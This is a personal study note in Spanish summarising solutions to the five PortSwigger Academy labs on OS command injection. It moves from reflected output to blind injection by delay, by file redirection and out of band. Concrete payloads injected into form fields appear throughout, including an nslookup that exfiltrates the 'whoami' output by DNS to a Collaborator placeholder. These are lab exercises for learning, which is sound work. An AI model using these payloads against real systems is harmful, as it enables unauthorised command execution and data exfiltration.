---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/os-command-injection"
formato: curso
leido: 
aliases:
  - PortSwigger command injection
tags:
  - dominio/web
---

# @portswigger-command-injection-labs

## De qué va

Academy de PortSwigger, módulo **OS command injection**. Cinco labs que recorren el eje de retroalimentación de [[MOC - Command injection]]: de salida directa a ciego por tiempo, por redirección a archivo y fuera de banda.

Criterio en el MOC; separadores y comandos por SO en [[Command injection - matriz de referencia]].

## Progresión del módulo

Salida visible → ciego por retardo → ciego con salida redirigida a archivo servido → ciego fuera de banda (DNS) → exfil fuera de banda.

## Labs

### OS command injection, simple case

> [!example]- Solución
> **Aísla:** salida reflejada → [[MOC - Command injection]]
>
> 1. La página de producto tiene "Check stock": `POST /product/stock` con `productId` y `storeId`. El backend arma un comando shell del tipo `stockreport.pl <productId> <storeId>` y devuelve su salida.
> 2. Como la salida ya se refleja, encadeno mi comando al del server con un separador de shell.
> 3. Confirmo inyección en `storeId`: `1& echo test &` → si aparece `test` en la respuesta, se ejecuta.
> 4. **Payload** (en `storeId`): `& whoami &`. El `&` termina el comando anterior, corre el mío y evita que el resto rompa.
> 5. **Confirma:** la respuesta del stock incluye el usuario (p. ej. `peter-XXXX`).

^simple

### Blind OS command injection with time delays

> [!example]- Solución
> **Aísla:** ciego por tiempo → [[MOC - Command injection]]
>
> 1. Formulario de feedback (`POST /feedback/submit`, campos `name`/`email`/`subject`/`message`). El comando corre server-side pero **no** devuelve salida.
> 2. Sin eco, uso el **tiempo de respuesta** como oráculo: un comando que tarda confirma ejecución.
> 3. **Payload** (en `email`, que suele tener menos validación): `email=x||ping+-c+10+127.0.0.1||`. El `||` corre el ping si lo anterior falla.
> 4. **Confirma:** la respuesta tarda ~10 s (10 pings). Sin inyección, es instantánea.

^ciego-tiempo

### Blind OS command injection with output redirection

> [!example]- Solución
> **Aísla:** ciego con salida a archivo → [[MOC - Command injection]]
>
> 1. Mismo feedback ciego, pero existe un directorio escribible que el server **sí sirve**: `/var/www/images/` (de donde salen las imágenes de producto).
> 2. Estrategia: redirigir la salida de mi comando a un archivo ahí, y después pedir ese archivo como si fuera una imagen.
> 3. **Payload** (en `email`): `email=x|| whoami > /var/www/images/output.txt ||`.
> 4. Recupero: `GET /image?filename=output.txt` → el "contenido de la imagen" es la salida de `whoami`.
> 5. **Confirma:** el archivo servido muestra el usuario.

^redireccion-archivo

### Blind OS command injection with out-of-band interaction

> [!example]- Solución
> **Aísla:** ciego fuera de banda → [[MOC - Command injection]]
>
> 1. Feedback ciego, sin directorio servible y sin que el tiempo baste. Canal lateral: forzar una **consulta DNS** a Burp Collaborator.
> 2. **Payload** (en `email`): `email=x|| nslookup BURP-COLLAB ||` (reemplazar por el subdominio de Collaborator).
> 3. **Confirma:** aparece una interacción DNS en Collaborator ⇒ el comando corrió. Este lab solo pide la interacción.

^oob-interaccion

### Blind OS command injection with out-of-band data exfiltration

> [!example]- Solución
> **Aísla:** exfil fuera de banda → [[MOC - Command injection]]
>
> 1. Igual que el anterior pero hay que **sacar el output** del comando por el DNS.
> 2. Truco: ejecutar `whoami` y poner su resultado como **subdominio** del nombre que resuelve la víctima.
> 3. **Payload** (en `email`, con substitución de comando): `email=x|| nslookup `whoami`.BURP-COLLAB ||` (equivalente con `$(whoami)`).
> 4. **Confirma:** en el log DNS de Collaborator llega `<usuario>.BURP-COLLAB`; ahí se lee el resultado.

^oob-exfil

## Qué me llevo

- [ ] Validar en lab → variantes de [[MOC - Command injection]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Separadores y comandos por SO → [[Command injection - matriz de referencia]]

## Notas

Los cinco labs son la base; inyección de argumentos (sin metacaracteres de shell) es otro eje → [[Argument injection - abuso de flags]], que no tiene lab acá.
